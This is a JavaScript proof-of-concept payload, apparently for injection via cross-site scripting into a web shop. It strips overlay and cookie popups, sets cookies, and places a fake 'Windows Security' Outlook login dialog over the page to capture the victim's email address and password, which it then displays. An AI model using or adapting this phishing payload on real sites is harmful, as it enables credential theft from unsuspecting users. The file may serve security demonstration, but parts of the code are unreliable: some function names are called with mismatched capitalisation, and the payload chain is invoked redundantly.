function displayLogMsg(inputLogMsg) {
  function formatTime(inputTimeDigit, inputTotalDigits) {
    return String(inputTimeDigit).padStart(inputTotalDigits, 0);
  }
  let currentTime = new Date();
  let currentTimeHr = formatTime(currentTime.getHours(), 2);
  let currentTimeMin = formatTime(currentTime.getMinutes(), 2);
  let currentTimeSec = formatTime(currentTime.getSeconds(), 2);
  let currentTimeMsec = formatTime(currentTime.getMilliseconds(), 3);
  console.log('[' + `${currentTimeHr}:${currentTimeMin}:${currentTimeSec}.${currentTimeMsec}` + '] ' + inputLogMsg);
}
// STEP 1 - REMOVE UNREQUIRED HTML ELEMENTS FROM DOM (E.G. COOKIE CONSENT POPUP)
async function checkDom() {
  // GET HTML ELEMENTS FROM PAGE TO REMOVE
  //   OVERLAY BACKGROUND
  const background = document.getElementsByClassName('cdk-overlay-container');
  //   COOKIE CONSENT POPUP
  const cookieConsentPopupDiv = document.getElementsByTagName('div');
  const cookieConsentPopup = cookieConsentPopupDiv[0].getAttribute('aria-label');
  // [CASE] ELEMENTS NOT PRESENT IN PAGE (WEB BROWSER DEPENDENT)
  if ((background.length == 0) && (cookieConsentPopup == null)) {
    displayLogMsg('NO DOM ELEMENTS TO REMOVE IN PAGE');
    startPoC();
  }
  // [CASE] ELEMENTS PRESENT IN PAGE (WEB BROWSER DEPENDENT)
  else {
    // ATTEMPT TO REMOVE ELEMENT - BACKGROUND
    if (background.length > 0) {
      displayLogMsg('REMOVING DOM ELEMENT - BACKGROUND');
      background[0].remove();
      backgroundDeleted = true;
    }
    // ATTEMPT TO REMOVE ELEMENT - POPUP
    if (cookieConsentPopup != null) {
      displayLogMsg('REMOVING DOM ELEMENT - COOKIE CONSENT POPUP');
      cookieConsentPopupDiv[0].remove();
      cookieConsentPopupDeleted = true;
    }
    // CHECK STATUS
    if ((!backgroundDeleted) || (!cookieConsentPopupDeleted)) {
      displayLogMsg('DOM ELEMENTS NOT DELETED => REPEATING CHECK');
      setTimeout(() => {
        checkDOM();
      }, 10);
    } else {
      displayLogMsg('DOM ELEMENTS DELETED');
      startPoC();
    }
  }
}
// STEP 2 - PREPARE EXPLOITATION CONTEXT (E.G. (RE)CONFIGURE COOKIES)
async function startPoc() {
  displayLogMsg('STARTING POC');
  // SET COOKIES
  //   DISABLE FURTHER POPUPS - WELCOME BANNER
  setCookie('welcomebanner_status', 'dismiss', '/', 1440, '');
  displayLogMsg('WELCOME BANNER POPUPS DISABLED');
  //   DISABLE FURTHER POPUPS - CONSENT COOKIE
  setCookie('cookieconsent_status', 'dismiss', '/', 1440, '');
  displayLogMsg('COOKIE CONSENT POPUPS DISABLED');
  // [CASE] RUN (PAYLOAD) ONCE ENABLED AND COOKIE NOT SET => SET RUNONCE COOKIE AND EXECUTE PAYLOAD
  if ((runOnce) && !(/^(.*;)?\s*winPhi\s*=\s*[^;]/.test(document.cookie))) {
    setCookie('winPhi', 'true', '/', 525600, '');
    displayLogMsg('RUNONCE COOKIE SET');
    executePayload();
  }
  // [CASE] RUN (PAYLOAD) ONCE NOT ENABLED => EXECUTE PAYLOAD
  if (!runOnce) {
    executePayload();
  }
}
function setCookie(inputCookieName, inputCookieValue, inputCookiePath, inputCookieExpiryMinutes, inputCookiePostfix) {
  const cookieExpiry = new Date(+ new Date() + inputCookieExpiryMinutes * 60 * 1000);
  document.cookie = inputCookieName + '=' + inputCookieValue + '; path=' + inputCookiePath + '; expires=' + cookieExpiry.toUTCString() + ';' + inputCookiePostfix;
}
// STEP 3 - EXECUTE PAYLOAD (HIGH-LEVEL OVERVIEW)
async function executePayload() {
  // PLACE WINDOWS LOGIN HTML ON TOP OF CURRENT PAGE
  addHtmlToCurrPage();
}
function addHtmlToCurrPage() {
  const phishDiv = document.createElement('div');
  phishDiv.innerHTML = windowsPhishHtml;
  document.getElementsByTagName('body')[0].appendChild(phishDiv);
  displayLogMsg('ADDED WINDOWS PHISH LOGIN HTML');
  // ADD EVENTLISTENER
  //   MONITOR PRESSING OF ENTER KEY EVENT
  document.getElementById('password').addEventListener('keyup', event => {
    if(event.key !== 'Enter') {
      return;
    }
    document.getElementById('okbutton').click();
    event.preventDefault();
  });
  //   MONITOR CLICK EVENTS ON CANCEL AND OK BUTTONS
  document.addEventListener("click", event => {
    if ((event.target.id === "okbutton") || (event.target.id === "cancelbutton")) {
      submitLoginForm();
    }
  });
  displayLogMsg('ADDED EVENT LISTENERS');
  // CHANGE ADDRESS BAR URI BY NAVIGATING TO DIFFERENT URI AND DISABLE BACK BUTTON
  window.location.href = window.location.href.split('#')[0] + '#products';
}
async function submitLoginForm() {
  const username = document.getElementById('username').value;
  const password = document.getElementById('password').value;
  const redirectUri = window.location.protocol + '//' + window.location.hostname + window.location.pathname;
  displayLogMsg('PHISHED WINDOWS CREDENTIALS:\n   Username: ' + username + '\n   Password: ' + password);
  alert('PHISHED WINDOWS CREDENTIALS:\n   Username: ' + username + '\n   Password: ' + password);
  window.open(redirectUri, '_self');
}
// HARDCODED VALUES
const windowsPhishHtml = `
<style>
  .button73 {
    width: 190px;
    height: 30px;
    background-color: #A9A9A9;
    border: none;
    color: black;
    text-align: center;
    text-decoration: none;
    display: inline-block;
    font-size: 14px;
    margin: 4px 2px;
    cursor: pointer;
  }
  .textbox73 {
    height: 26px;
    background-color: #E5E5E5;
    color: black;
    text-indent: 5px;
    border: 1px solid black;
  }
  .textbox73:focus {
    background-color: white;
    border: 1px solid #0080FF;
    box-shadow: none;
    outline: none;
  }
  .checkbox73 input {
    display: none;
  }
  .checkbox73 .checkmark73 {
    position: relative;
    display: inline-block;
    margin-left: 4px;
    margin-top: 4px;
    height: 14px;
    width: 14px;
    background-color: #E5E5E5;
    border: 2px solid black;
  }
  .checkbox73 .checkmark73:after {
    content: "";
    position: absolute;
    display: none;
    left: 4px;
    top: 0px;
    width: 5px;
    height: 8px;
    border: solid black;
    border-width: 0 2px 2px 0;
    transform: rotate(45deg);
  }
  .checkbox73 input:checked ~ .checkmark73:after {
    display: block;
  }
</style>
<div id="bg" style="position: fixed; z-index: 100; width: 100%; height: 100%; background-color: #000000; opacity: 0.6; top: 0; left: 0; margin: 0;">
</div>
<div id="credsform" style="position: fixed; z-index: 101; top: 30%; left: 50%; transform: translate(-50%); width: 420px; height: 300px; padding: 0px; background-color: #D2D2D2; border:1px solid black; font-family: Calibri, sans-serif; font-size: 12px;">
  <p style="color: #333333; line-height: 1.166; margin-left: 12px; margin-top: 8px; font-size: 10px; user-select: none;">Windows Security</p>
  <p style="color: #333333; line-height: 1.166; margin-left: 12px; margin-top: 14px; font-size: 18px; user-select: none;">Microsoft Outlook</p>
  <p style="color: #333333; line-height: 1.166; margin-left: 12px; margin-top: 18px; font-size: 12px; user-select: none;">Connecting to outlook.office365.com</p>
  <form onsubmit="return false;">
    <p style="margin-left: 12px; margin-top: 16px;"><input class="textbox73" type="text" name="username" id="username" placeholder="Email address" size="32" autofocus></p>
    <p style="margin-left: 12px; margin-top: 10px;"><input class="textbox73" type="password" name="password" id="password" placeholder="Password" size="32"></p>
    <p style="margin-left: 8px; margin-top: 14px; user-select: none;"><label class="checkbox73"><input type="checkbox" name="checkbox" id="checkbox"><span class="checkmark73"></span></label><label style="color: #333333; line-height: 1.166; margin-left: 6px; font-size: 12px; vertical-align: super;">Remember my credentials</label></p>
    <p style="margin-left: 12px; margin-top: 30px;"><input class="button73" type="button" name="okbutton" id="okbutton" value="OK"><input class="button73" type="button" name="cancelbutton" id="cancelbutton" value="Cancel"></p>
  </form>
</div>
`;
const runOnce = true;
let backgroundDeleted = false;
let cookieConsentPopupDeleted = false;
// START
checkDom()
  .then(result => startPoc())
  .then(result => executePayload());
// EoF
